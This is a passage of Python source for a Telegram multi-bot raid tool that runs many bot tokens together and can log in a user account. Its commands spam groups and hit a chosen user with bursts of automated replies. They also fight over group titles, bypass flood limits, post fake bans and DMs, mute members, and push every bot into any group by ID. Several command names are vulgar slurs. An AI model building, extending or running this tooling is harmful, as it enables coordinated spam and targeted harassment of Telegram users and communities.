    /gcpfpadd — Reply to a photo to add it to the running PFP rotation.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    chat_id = update.effective_chat.id
    msg   = update.message.reply_to_message or update.message
    photo = None
    if msg.photo:
        photo = msg.photo[-1]
    elif msg.document and getattr(msg.document, "mime_type", "").startswith("image"):
        photo = msg.document
    if not photo:
        return await update.message.reply_text("Reply to a photo with /gcpfpadd")
    data = await _download_tg_photo(context.bot, photo.file_id)
    if not data:
        return await update.message.reply_text("❌ Photo download failed.")
    if chat_id not in gcpfp_photos:
        gcpfp_photos[chat_id] = []
    gcpfp_photos[chat_id].append(data)
    await update.message.reply_text(
        f"✅ Photo added!\n📸 Total in rotation: {len(gcpfp_photos[chat_id])}"
    )


async def gcpfpset_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /gcpfpset — Reply to a photo to set the GC photo ONCE (no loop).
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    chat_id = update.effective_chat.id
    bots  = [b for b in all_bot_instances if b is not None] or [context.bot]
    msg   = update.message.reply_to_message or update.message
    photo = None
    if msg.photo:
        photo = msg.photo[-1]
    elif msg.document and getattr(msg.document, "mime_type", "").startswith("image"):
        photo = msg.document
    if not photo:
        return await update.message.reply_text("Reply to a photo with /gcpfpset")
    wait_msg = await update.message.reply_text("⬇️ Setting GC photo...")
    data = await _download_tg_photo(context.bot, photo.file_id)
    if not data:
        return await wait_msg.edit_text("❌ Photo download failed.")
    for bot in bots:
        try:
            await bot.set_chat_photo(chat_id, photo=io.BytesIO(data))
            return await wait_msg.edit_text("✅ 𝐆𝐂 𝐏𝐡𝐨𝐭𝐨 𝐒𝐞𝐭!")
        except Exception:
            continue
    await wait_msg.edit_text("❌ Failed — make sure bot has change_info permission.")


async def gcpfpclear_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /gcpfpclear — Delete the current GC profile photo.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    for bot in bots:
        try:
            await bot.delete_chat_photo(chat_id)
            return await update.message.reply_text("🗑 𝐆𝐂 𝐏𝐡𝐨𝐭𝐨 𝐑𝐞𝐦𝐨𝐯𝐞𝐝")
        except Exception:
            continue
    await update.message.reply_text("❌ Failed to remove GC photo.")


async def stopgcpfp_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /stopgcpfp — Stop the GC PFP loop.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    chat_id = update.effective_chat.id
    gcpfp_photos.pop(chat_id, None)
    stopped = await task_controller.stop_task(chat_id, "gcpfp")
    if stopped:
        await update.message.reply_text("🛑 𝐆𝐂 𝐏𝐅𝐏 𝐋𝐨𝐨𝐩 𝐒𝐓𝐎𝐏𝐏𝐄𝐃")
    else:
        await update.message.reply_text("No GC PFP loop running here.")


async def gcpfpstatus_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /gcpfpstatus — Show GC PFP loop status.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    chat_id = update.effective_chat.id
    running = task_controller.is_running(chat_id, "gcpfp")
    count   = len(gcpfp_photos.get(chat_id, []))
    if running:
        await update.message.reply_text(
            f"🖼 𝐆𝐂 𝐏𝐅𝐏 𝐋𝐎𝐎𝐏: 🟢 Running\n"
            f"📸 Photos in rotation: {count}\n"
            f"/gcpfpadd to add more · /stopgcpfp to stop"
        )
    else:
        await update.message.reply_text(
            "🖼 𝐆𝐂 𝐏𝐅𝐏 𝐋𝐎𝐎𝐏: 🔴 Stopped\n"
            "Reply to a photo with /gcpfp [delay] to start"
        )


# ══════════════════════════════════════════════════════════════════
#  BOT NAME & PFP CHANGER
# ══════════════════════════════════════════════════════════════════

async def botname_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /botname <new name>
    Change ALL bots' display name at once.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    name = " ".join(context.args).strip() if context.args else ""
    if not name:
        return await update.message.reply_text("Usage: /botname <new name>")
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    results: List[str] = []
    for bot in bots:
        try:
            await bot.set_my_name(name)
            me = await bot.get_me()
            results.append(f"✅ @{me.username or 'bot'}")
            await asyncio.sleep(0.3)
        except Exception as e:
            try:
                me = await bot.get_me()
                results.append(f"❌ @{me.username}: {e}")
            except Exception:
                results.append(f"❌ {e}")
    await update.message.reply_text(
        f"📛 𝐁𝐨𝐭 𝐍𝐚𝐦𝐞 → \"{name}\"\n" + "\n".join(results)
    )


async def botpfp_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /botpfp — Reply to a photo to change ALL bots' PFP via BotFather automation.
    Requires user account to be connected.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    if not _PYRO_AVAILABLE:
        return await update.message.reply_text("❌ Pyrogram not installed.")
    client = await _get_pyro()
    if not client:
        return await update.message.reply_text(
            "❌ User account not connected.\nSetup: /setapi → /userlogin → /userotp"
        )
    msg   = update.message.reply_to_message or update.message
    photo = None
    if msg.photo:
        photo = msg.photo[-1]
    elif msg.document and getattr(msg.document, "mime_type", "").startswith("image"):
        photo = msg.document
    if not photo:
        return await update.message.reply_text(
            "Reply to a photo with /botpfp to set all bots' profile picture"
        )
    wait_msg = await update.message.reply_text("⬇️ Downloading & updating bot PFPs via BotFather...")
    data = await _download_tg_photo(context.bot, photo.file_id)
    if not data:
        return await wait_msg.edit_text("❌ Photo download failed.")
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    results: List[str] = []
    for bot in bots:
        username = None
        try:
            me       = await bot.get_me()
            username = me.username
            if not username:
                results.append("❌ Bot has no username, skipped")
                continue
            await client.send_message("BotFather", "/setuserpic")
            await asyncio.sleep(1.5)
            await client.send_message("BotFather", f"@{username}")
            await asyncio.sleep(1.5)
            await client.send_photo("BotFather", photo=io.BytesIO(data))
            await asyncio.sleep(2.0)
            results.append(f"✅ @{username} PFP sent to BotFather")
        except Exception as e:
            results.append(f"❌ @{username or 'bot'}: {e}")
        await asyncio.sleep(1.0)
    await wait_msg.edit_text(
        "🖼 𝐁𝐨𝐭 𝐏𝐅𝐏 𝐔𝐩𝐝𝐚𝐭𝐞:\n" + "\n".join(results)
    )


# ══════════════════════════════════════════════════════════════════
#  GLOBAL CONTROL (control all GCs from one place)
# ══════════════════════════════════════════════════════════════════

async def globalstop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /globalstop — Stop ALL tasks (NC, spam, etc.) in ALL known groups instantly.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    total = 0
    for cid in list(known_chats):
        total += await task_controller.stop_all_for_chat(cid)
    await update.message.reply_text(
        f"🛑 𝐆𝐋𝐎𝐁𝐀𝐋 𝐒𝐓𝐎𝐏\n"
        f"Stopped {total} tasks across {len(known_chats)} known groups."
    )


async def globalannounce_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /globalannounce <message> — Send a message to ALL known groups at once.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    text = " ".join(context.args).strip() if context.args else ""
    if not text:
        return await update.message.reply_text("Usage: /globalannounce <message>")
    sent = failed = 0
    for cid in list(known_chats):
        try:
            await context.bot.send_message(cid, text)
            sent += 1
            await asyncio.sleep(0.2)
        except Exception:
            failed += 1
    await update.message.reply_text(
        f"📢 𝐆𝐋𝐎𝐁𝐀𝐋 𝐀𝐍𝐍𝐎𝐔𝐍𝐂𝐄\n"
        f"✅ Sent: {sent}  |  ❌ Failed: {failed}"
    )


async def globalmute_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /globalmute — Turn ON mute in ALL known groups.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    added = sum(1 for cid in known_chats if cid not in mute_chats)
    mute_chats.update(known_chats)
    await update.message.reply_text(
        f"🔇 𝐆𝐋𝐎𝐁𝐀𝐋 𝐌𝐔𝐓𝐄 𝐎𝐍\n"
        f"Muted {added} groups.\n"
        f"/globalunmute to undo."
    )


async def globalunmute_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /globalunmute — Turn OFF mute in ALL known groups.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    removed = sum(1 for cid in known_chats if cid in mute_chats)
    for cid in known_chats:
        mute_chats.discard(cid)
    await update.message.reply_text(
        f"🔊 𝐆𝐋𝐎𝐁𝐀𝐋 𝐌𝐔𝐓𝐄 𝐎𝐅𝐅\n"
        f"Unmuted {removed} groups."
    )


async def addallin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /addallin <gc_id> — Add ALL configured bots to ANY group by chat ID.
    You don't need to be in the group. Get IDs from /gclist.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    client = await _get_pyro()
    if not client:
        return await update.message.reply_text(
            "❌ User account not connected.\nSetup: /setapi → /userlogin → /userotp"
        )
    if not context.args:
        return await update.message.reply_text(
            "Usage: /addallin <gc_id>\n"
            "Get gc_id with /gclist"
        )
    try:
        target = int(context.args[0])
    except ValueError:
        return await update.message.reply_text("❌ gc_id must be a number.")
    wait_msg = await update.message.reply_text(f"⏳ Adding all bots to `{target}`…", parse_mode="Markdown")
    results: List[str] = []
    for bot in all_bot_instances:
        try:
            me = await bot.get_me()
            uname = me.username
            if not uname:
                continue
            await client.add_chat_members(target, uname)
            results.append(f"✅ @{uname}")
            await asyncio.sleep(0.5)
        except UserAlreadyParticipant:
            try:
                me = await bot.get_me()
                results.append(f"ℹ️ @{me.username} already in")
            except Exception:
                pass
        except Exception as e:
            try:
                me = await bot.get_me()
                results.append(f"❌ @{me.username}: {type(e).__name__}")
            except Exception:
                results.append(f"❌ {type(e).__name__}")
    await wait_msg.edit_text(
        f"👥 𝐀𝐝?? 𝐀𝐥𝐥 𝐈𝐧 `{target}`:\n" + ("\n".join(results) or "No results."),
        parse_mode="Markdown"
    )


def _extract_base(raw: str, prefixes: tuple, context) -> str:
    for prefix in prefixes:
        if raw.lower().startswith(prefix.lower()):
            return raw[len(prefix):].strip()
    return " ".join(context.args) if context.args else ""


_SAAVN_MIRRORS = [
    "https://saavn.dev/api/search/songs?query={q}&page=1&limit=3",
    "https://saavn-api-privateciy.vercel.app/api/search/songs?query={q}&page=1&limit=3",
    "https://saavnapi-six.vercel.app/api/search/songs?query={q}&page=1&limit=3",
]

def _saavn_search_sync(query: str):
    q = urllib.parse.quote(query)
    headers = {"User-Agent": "Mozilla/5.0"}
    data = None
    last_err = None
    for mirror in _SAAVN_MIRRORS:
        try:
            url = mirror.format(q=q)
            req = urllib.request.Request(url, headers=headers)
            with urllib.request.urlopen(req, timeout=8) as r:
                data = json.loads(r.read())
            break
        except Exception as e:
            last_err = e
            continue
    if data is None:
        raise Exception(f"All mirrors failed. Last error: {last_err}")
    results = data.get("data", {}).get("results", [])
    if not results:
        return None
    song = results[0]
    dl_list = song.get("downloadUrl") or []
    dl_url = None
    for quality in ("320kbps", "160kbps", "96kbps"):
        for entry in dl_list:
            if entry.get("quality") == quality:
                dl_url = entry.get("url")
                break
        if dl_url:
            break
    if not dl_url and dl_list:
        dl_url = dl_list[-1].get("url")
    if not dl_url:
        return None
    title = song.get("name", "Unknown")
    artists_raw = song.get("artists") or {}
    if isinstance(artists_raw, dict):
        primary = artists_raw.get("primary") or []
        artist = ", ".join(a.get("name", "") for a in primary) if primary else "Unknown"
    elif isinstance(artists_raw, str):
        artist = artists_raw
    else:
        artist = "Unknown"
    duration = int(song.get("duration") or 0)
    return {"title": title, "artist": artist, "duration": duration, "url": dl_url}


def _download_audio_sync(url: str) -> bytes:
    """Blocking download — run inside executor."""
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return r.read()


async def song_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +song <song name>  or  /song <song name>
    Searches JioSaavn, downloads the best quality MP3, and sends as audio.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    query = _extract_base(raw, ("+song", "💦song", "/song"), context)
    if not query:
        return await update.message.reply_text(
            "Usage: +song <song name>\nExample: +song Believer Imagine Dragons"
        )

    searching_msg = await update.message.reply_text(f"🔍 Searching: {query}…")
    loop = asyncio.get_event_loop()

    try:
        info = await loop.run_in_executor(None, _saavn_search_sync, query)
    except Exception as e:
        await searching_msg.edit_text(f"❌ Search failed: {e}")
        return

    if not info:
        await searching_msg.edit_text("❌ Song not found on JioSaavn. Try a different name.")
        return

    await searching_msg.edit_text(
        f"🎵 Found: *{info['title']}* — {info['artist']}\n⬇️ Downloading…",
        parse_mode="Markdown",
    )

    try:
        audio_bytes = await asyncio.wait_for(
            loop.run_in_executor(None, _download_audio_sync, info["url"]),
            timeout=45,
        )
    except asyncio.TimeoutError:
        await searching_msg.edit_text("❌ Download timed out. Try again.")
        return
    except Exception as e:
        await searching_msg.edit_text(f"❌ Download failed: {e}")
        return

    audio_file = io.BytesIO(audio_bytes)
    audio_file.name = f"{info['title'][:40]}.mp3"

    bot = all_bot_instances[0] if all_bot_instances else context.bot
    try:
        await bot.send_audio(
            chat_id=update.effective_chat.id,
            audio=audio_file,
            title=info["title"],
            performer=info["artist"],
            duration=info["duration"] or None,
            caption=f"🎵 *{info['title']}*\n👤 {info['artist']}\n\n💦 𝘣𝘺 𝐒𝐚𝐬𝐮𝐤𝐞 ⚡",
            parse_mode="Markdown",
        )
        await searching_msg.delete()
    except Exception as e:
        await searching_msg.edit_text(f"❌ Failed to send audio: {e}")


async def message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message or not update.message.from_user or not update.effective_chat:
        return

    chat_id = update.effective_chat.id
    known_chats.add(chat_id)
    uid = update.message.from_user.id
    msg = (update.message.text or "").strip()
    msg_lower = msg.lower()

    if chat_id in mute_chats and not is_admin(uid):
        try:
            await update.message.delete()
        except Exception:
            pass
        return

    if chat_id in autoreact_chats and update.message.message_id:
        style = autoreact_chats[chat_id]
        react_bots = [b for b in all_bot_instances if b is not None] or [context.bot]
        asyncio.create_task(_do_react(react_bots, chat_id, update.message.message_id, style))

    if msg_lower.startswith("+horneync") or msg_lower.startswith("💦horneync"):
        if is_admin(uid):
            await horneync_handler(update, context)
        return

    if msg_lower.startswith("+ohyesnc") or msg_lower.startswith("💦ohyesnc"):
        if is_admin(uid):
            await ohyesnc_handler(update, context)
        return

    if msg_lower.startswith("+stealthnc") or msg_lower.startswith("💦stealthnc"):
        if is_admin(uid):
            await stealthnc_handler(update, context)
        return

    if msg_lower.startswith("+lundnc") or msg_lower.startswith("💦lundnc"):
        if is_admin(uid):
            await lundnc_handler(update, context)
        return

    if msg_lower.startswith("+bhosdanc") or msg_lower.startswith("💦bhosdanc"):
        if is_admin(uid):
            await bhosdanc_handler(update, context)
        return

    if msg_lower.startswith("+areync") or msg_lower.startswith("💦areync"):
        if is_admin(uid):
            await areync_handler(update, context)
        return

    if msg_lower.startswith("+hatnc") or msg_lower.startswith("💦hatnc"):
        if is_admin(uid):
            await hatnc_handler(update, context)
        return

    if msg_lower.startswith("+😭nc") or msg_lower.startswith("💦😭nc") or msg_lower.startswith("+crync") or msg_lower.startswith("💦crync"):
        if is_admin(uid):
            await crync_handler(update, context)
        return

    if msg_lower.startswith("+DRACOnc") or msg_lower.startswith("💦DRACOnc"):
        if is_admin(uid):
            await DRACOnc_handler(update, context)
        return

    if msg_lower.startswith("+kentonc") or msg_lower.startswith("💦kentonc"):
        if is_admin(uid):
            await kentonc_handler(update, context)
        return

    if msg_lower.startswith("+cr7nc") or msg_lower.startswith("💦cr7nc"):
        if is_admin(uid):
            await cr7nc_handler(update, context)
        return

    if msg_lower.startswith("+tripnc") or msg_lower.startswith("💦tripnc"):
        if is_admin(uid):
            await tripnc_handler(update, context)
        return

    if msg_lower.startswith("+ultranc") or msg_lower.startswith("💦ultranc"):
        if is_admin(uid):
            await ultranc_handler(update, context)
        return

    if msg_lower.startswith("+pairnc") or msg_lower.startswith("💦pairnc"):
        if is_admin(uid):
            await pairnc_handler(update, context)
        return

    if msg_lower.startswith("+infernc")  or msg_lower.startswith("💦infernc"):
        if is_admin(uid): await infernc_handler(update, context)
        return
    if msg_lower.startswith("+voidnc")   or msg_lower.startswith("💦voidnc"):
        if is_admin(uid): await voidnc_handler(update, context)
        return
    if msg_lower.startswith("+stormnc")  or msg_lower.startswith("💦stormnc"):
        if is_admin(uid): await stormnc_handler(update, context)
        return
    if msg_lower.startswith("+bloodnc")  or msg_lower.startswith("💦bloodnc"):
        if is_admin(uid): await bloodnc_handler(update, context)
        return
    if msg_lower.startswith("+divinenc") or msg_lower.startswith("💦divinenc"):
        if is_admin(uid): await divinenc_handler(update, context)
        return

    if msg_lower.startswith("+boldnc") or msg_lower.startswith("💦boldnc"):
        if is_admin(uid): await boldnc_handler(update, context)
        return
    if msg_lower.startswith("+italicnc") or msg_lower.startswith("💦italicnc"):
        if is_admin(uid): await italicnc_handler(update, context)
        return
    if msg_lower.startswith("+cursivenc") or msg_lower.startswith("💦cursivenc"):
        if is_admin(uid): await cursivenc_handler(update, context)
        return
    if msg_lower.startswith("+bubblenc") or msg_lower.startswith("💦bubblenc"):
        if is_admin(uid): await bubblenc_handler(update, context)
        return
    if msg_lower.startswith("+smallcapsnc") or msg_lower.startswith("💦smallcapsnc"):
        if is_admin(uid): await smallcapsnc_handler(update, context)
        return
    if msg_lower.startswith("+flipnc") or msg_lower.startswith("💦flipnc"):
        if is_admin(uid): await flipnc_handler(update, context)
        return

    if msg_lower.startswith("+loading") or msg_lower.startswith("💦loading"):
        if is_admin(uid): await loading_cmd(update, context)
        return
    if msg_lower.startswith("+countdown") or msg_lower.startswith("💦countdown"):
        if is_admin(uid): await countdown_cmd(update, context)
        return
    if msg_lower.startswith("+typewrite") or msg_lower.startswith("💦typewrite"):
        if is_admin(uid): await typewrite_cmd(update, context)
        return
    if msg_lower.startswith("+spinner") or msg_lower.startswith("💦spinner"):
        if is_admin(uid): await spinner_cmd(update, context)
        return
    if msg_lower.startswith("+glitch") or msg_lower.startswith("💦glitch"):
        if is_admin(uid): await glitch_cmd(update, context)
        return
    if msg_lower.startswith("+matrix") or msg_lower.startswith("💦matrix"):
        if is_admin(uid): await matrixtroll_cmd(update, context)
        return

    if msg_lower.startswith("+DRACO10") or msg_lower.startswith("💦DRACO10"):
        if is_admin(uid): await DRACO10_handler(update, context)
        return
    if msg_lower.startswith("+DRACO1")  or msg_lower.startswith("💦DRACO1"):
        if is_admin(uid): await DRACO1_handler(update, context)
        return
    if msg_lower.startswith("+DRACO2")  or msg_lower.startswith("💦DRACO2"):
        if is_admin(uid): await DRACO2_handler(update, context)
        return
    if msg_lower.startswith("+DRACO3")  or msg_lower.startswith("💦DRACO3"):
        if is_admin(uid): await DRACO3_handler(update, context)
        return
    if msg_lower.startswith("+DRACO4")  or msg_lower.startswith("💦DRACO4"):
        if is_admin(uid): await DRACO4_handler(update, context)
        return
    if msg_lower.startswith("+DRACO5")  or msg_lower.startswith("💦DRACO5"):
        if is_admin(uid): await DRACO5_handler(update, context)
        return
    if msg_lower.startswith("+DRACO6")  or msg_lower.startswith("💦DRACO6"):
        if is_admin(uid): await DRACO6_handler(update, context)
        return
    if msg_lower.startswith("+DRACO7")  or msg_lower.startswith("💦DRACO7"):
        if is_admin(uid): await DRACO7_handler(update, context)
        return
    if msg_lower.startswith("+DRACO8")  or msg_lower.startswith("💦DRACO8"):
        if is_admin(uid): await DRACO8_handler(update, context)
        return
    if msg_lower.startswith("+DRACO9")  or msg_lower.startswith("💦DRACO9"):
        if is_admin(uid): await DRACO9_handler(update, context)
        return

    if msg_lower.startswith("+aiimg") or msg_lower.startswith("💦aiimg"):
        if is_admin(uid):
            await aiimg_cmd(update, context)
        return

    if msg_lower.startswith("+purenc") or msg_lower.startswith("💦purenc"):
        if is_admin(uid):
            await purenc_handler(update, context)
        return

    if msg_lower.startswith("+randnc") or msg_lower.startswith("💦randnc"):
        if is_admin(uid):
            await randnc_handler(update, context)
        return

    if msg_lower.startswith("+burnc") or msg_lower.startswith("💦burnc"):
        if is_admin(uid):
            await burnc_handler(update, context)
        return

    if msg_lower.startswith("+aahnc") or msg_lower.startswith("💦aahnc"):
        if is_admin(uid):
            await aahnc_handler(update, context)
        return

    if msg_lower.startswith("+ncwar") or msg_lower.startswith("💦ncwar"):
        if is_admin(uid):
            await ncwar_cmd(update, context)
        return

    if msg_lower.startswith("+autoreact") or msg_lower.startswith("💦autoreact"):
        if is_admin(uid):
            await autoreact_cmd(update, context)
        return

    if msg_lower.startswith("+heartreact") or msg_lower.startswith("💦heartreact"):
        if is_admin(uid):
            await heartreact_cmd(update, context)
        return

    if msg_lower.startswith("+boomreact") or msg_lower.startswith("💦boomreact"):
        if is_admin(uid):
            await boomreact_cmd(update, context)
        return

    if msg_lower.startswith("+customreact") or msg_lower.startswith("💦customreact"):
        if is_admin(uid):
            await customreact_cmd(update, context)
        return

    if msg_lower.startswith("+song") or msg_lower.startswith("💦song"):
        if is_admin(uid):
            await song_cmd(update, context)
        return

    if msg_lower.startswith("+slidereply") or msg_lower.startswith("💦slidereply"):
        if is_admin(uid):
            await slidereply_cmd(update, context)
        return

    if msg_lower.startswith("+slide") and not msg_lower.startswith("+slidereply"):
        if is_admin(uid):
            await plus_slide(update, context)
        return

    if msg_lower.startswith("+spam") or msg_lower.startswith("💦spam"):
        if is_admin(uid):
            await spam_cmd(update, context)
        return

    if msg_lower.startswith("+autoreply") or msg_lower.startswith("💦autoreply"):
        if is_admin(uid):
            await autoreply_cmd(update, context)
        return

    if msg_lower.startswith("+targetreply") or msg_lower.startswith("💦targetreply"):
        if is_admin(uid):
            await targetreply_cmd(update, context)
        return

    if chat_id in autoreply_chats and not is_admin(uid):
        reply_text = autoreply_chats[chat_id]
        bot = all_bot_instances[0] if all_bot_instances else context.bot
        async def _do_autoreply():
            try:
                await bot.send_message(
                    chat_id,
                    reply_text,
                    reply_to_message_id=update.message.message_id,
                )
            except Exception:
                pass
        asyncio.create_task(_do_autoreply())

    tr = targetreply_chats.get(chat_id)
    if tr and uid == tr["uid"] and not is_admin(uid):
        reply_text = tr["text"]
        bot = all_bot_instances[0] if all_bot_instances else context.bot
        async def _do_targetreply():
            try:
                await bot.send_message(
                    chat_id,
                    reply_text,
                    reply_to_message_id=update.message.message_id,
                )
            except Exception:
                pass
        asyncio.create_task(_do_targetreply())

    target_uid = slide_reply_targets.get(chat_id)
    if target_uid and uid == target_uid and not is_admin(uid):
        bots = [b for b in all_bot_instances if b is not None] or [context.bot]
        mid = update.message.message_id
        async def _bot_burst(bot):
            await _slide_reply_burst(bot, chat_id, mid, count=5)
        asyncio.create_task(
            asyncio.gather(*[_bot_burst(b) for b in bots], return_exceptions=True)
        )


async def title_change_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    Fires on every NEW_CHAT_TITLE service message.

    1. ncdel ON → delete the service message (makes enemy NC invisible).
    2. ncwar ON → override enemy title back to our text immediately.

    Both can be active simultaneously.
    Only primary bot acts to avoid duplicate actions.
    """
    if not update.message or not update.effective_chat:
        return

    chat_id = update.effective_chat.id
    changer = update.message.from_user

    if chat_id in ncdel_chats:
        changer_id = changer.id if changer else 0
        our_bot_ids = {getattr(b, "id", 0) for b in all_bot_instances if b}
        if changer_id not in our_bot_ids and not is_admin(changer_id):
            try:
                await update.message.delete()
            except Exception:
                pass

    if chat_id in ncwar_targets and _is_primary_bot(context):
        changer_id = changer.id if changer else 0
        our_bot_ids = {getattr(b, "id", 0) for b in all_bot_instances if b}
        if changer_id not in our_bot_ids:
            base = ncwar_targets[chat_id]
            bots = [b for b in all_bot_instances if b is not None] or [context.bot]
            name = _build_name(base, [""])

            async def _override(bot):
                try:
                    await bot.set_chat_title(chat_id, name)
                except Exception:
                    pass

            await asyncio.gather(*[_override(bot) for bot in bots], return_exceptions=True)


def _register_handlers(app):
    cmds = {
        "start":       start_cmd,
        "help":        help_cmd,
        "stop":        stop_cmd,
        "addsudo":     addsudo_cmd,
        "removesudo":  removesudo_cmd,
        "sudolist":    sudolist_cmd,
        "bots":        bots_info_cmd,
        "leave":       leave_cmd,
        "purge":       purge_cmd,
        "mute":        mute_cmd,
        "ncdel":       ncdel_cmd,
        "ncwar":       ncwar_cmd,
        "stopncwar":   stopncwar_cmd,
        "gclist":      gclist_cmd,
        "restrict":        restrict_cmd,
        "unrestrict":      unrestrict_cmd,
        "stopreact":       stopreact_cmd,
        "setmenuphoto":    setmenuphoto_cmd,
        "setmenuvideo":    setmenuvideo_cmd,
        "clearmenu":       clearmenu_cmd,
        "slidereply":         slidereply_cmd,
        "stopslidereply":     stopslidereply_cmd,
        "slide":              plus_slide,
        "spam":               spam_cmd,
        "stopspam":           stopspam_cmd,
        "autoreply":          autoreply_cmd,
        "stopautoreply":      stopautoreply_cmd,
        "targetreply":        targetreply_cmd,
        "stoptargetreply":    stoptargetreply_cmd,
        "customreact":        customreact_cmd,
        "song":               song_cmd,
        "floodbypass":        floodbypass_cmd,
        "setapi":             setapi_cmd,
        "userlogin":          userlogin_cmd,
        "userotp":            userotp_cmd,
        "usesms":             usesms_cmd,
        "user2fa":            user2fa_cmd,
        "userlogout":         userlogout_cmd,
        "userstatus":         userstatus_cmd,
        "addbot":             addbot_cmd,
        "addallbots":         addallbots_cmd,
        "promotebot":         promotebot_cmd,
        "promoteallbots":     promoteallbots_cmd,
        "kickbot":            kickbot_cmd,
        "kickallbots":        kickallbots_cmd,
        "creategc":           creategc_cmd,
        "gcpfp":              gcpfp_cmd,
        "gcpfpadd":           gcpfpadd_cmd,
        "gcpfpset":           gcpfpset_cmd,
        "gcpfpclear":         gcpfpclear_cmd,
        "stopgcpfp":          stopgcpfp_cmd,
        "gcpfpstatus":        gcpfpstatus_cmd,
        "botname":            botname_cmd,
        "botpfp":             botpfp_cmd,
        "globalstop":         globalstop_cmd,
        "globalannounce":     globalannounce_cmd,
        "globalmute":         globalmute_cmd,
        "globalunmute":       globalunmute_cmd,
        "addallin":           addallin_cmd,
        "pairnc":             pairnc_handler,
        "fakeban":            fakeban_cmd,
        "fakekick":           fakekick_cmd,
        "fakewarn":           fakewarn_cmd,
        "fakedm":             fakedm_cmd,
        "randnc":      randnc_handler,
        "burnc":       burnc_handler,
        "ohyesnc":     ohyesnc_handler,
        "aahnc":       aahnc_handler,
        "horneync":    horneync_handler,
        "Horneync":    horneync_handler,
        "purenc":      purenc_handler,
        "stealthnc":   stealthnc_handler,
        "lundnc":      lundnc_handler,
        "Lundnc":      lundnc_handler,
        "bhosdanc":    bhosdanc_handler,
        "Bhosdanc":    bhosdanc_handler,
        "areync":      areync_handler,
        "hatnc":       hatnc_handler,
        "crync":       crync_handler,
        "aiimg":       aiimg_cmd,
        "DRACOnc":     DRACOnc_handler,
        "kentonc":     kentonc_handler,
        "cr7nc":       cr7nc_handler,
        "tripnc":      tripnc_handler,
        "ultranc":     ultranc_handler,
        "infernc":     infernc_handler,
        "voidnc":      voidnc_handler,
        "stormnc":     stormnc_handler,
        "bloodnc":     bloodnc_handler,
        "divinenc":    divinenc_handler,
        "DRACO1":     DRACO1_handler,
        "DRACO2":     DRACO2_handler,
        "DRACO3":     DRACO3_handler,
        "DRACO4":     DRACO4_handler,
        "DRACO5":     DRACO5_handler,
        "DRACO6":     DRACO6_handler,
        "DRACO7":     DRACO7_handler,
        "DRACO8":     DRACO8_handler,
        "DRACO9":     DRACO9_handler,
        "DRACO10":    DRACO10_handler,
    }
    _any_cmds = {"addbot", "addallbots"}
    for cmd, h in cmds.items():
        if callable(h):
            decorator = _dedup_any if cmd in _any_cmds else _dedup
            app.add_handler(CommandHandler(cmd, decorator(h)))

    app.add_handler(MessageHandler(
        filters.StatusUpdate.NEW_CHAT_TITLE,
        title_change_handler
    ))

    app.add_handler(MessageHandler(
        filters.TEXT & ~filters.COMMAND,
        _dedup(message_handler)
    ))


async def run_bots():
    global all_bot_instances, all_apps

    all_tokens = get_base_tokens() + [
        t for t in extra_tokens if t not in get_base_tokens()
    ]
    print(f"🚀 Starting {len(all_tokens)} bots... (💦 NC BOT)")

    from telegram.request import HTTPXRequest
    req_cfg = HTTPXRequest(
        connection_pool_size=500,
        read_timeout=30,
        write_timeout=30,
        connect_timeout=30,
        pool_timeout=5,
    )

    apps = []
    for token in all_tokens:
        if "YOUR_BOT" in token:
            continue
        try:
            app = Application.builder().token(token).request(req_cfg).build()
            _register_handlers(app)
            await app.initialize()
            await app.start()
            if app.updater:
                await app.updater.start_polling(drop_pending_updates=True)
            apps.append(app)
            all_apps.append(app)
            try:
                me = await app.bot.get_me()
                print(f"✅ @{me.username} ready")
            except Exception:
                print(f"✅ Bot started (unknown username)")
        except Exception as e:
            print(f"❌ Token {token[:15]}...: {e}")

    all_bot_instances.clear()
    for app in apps:
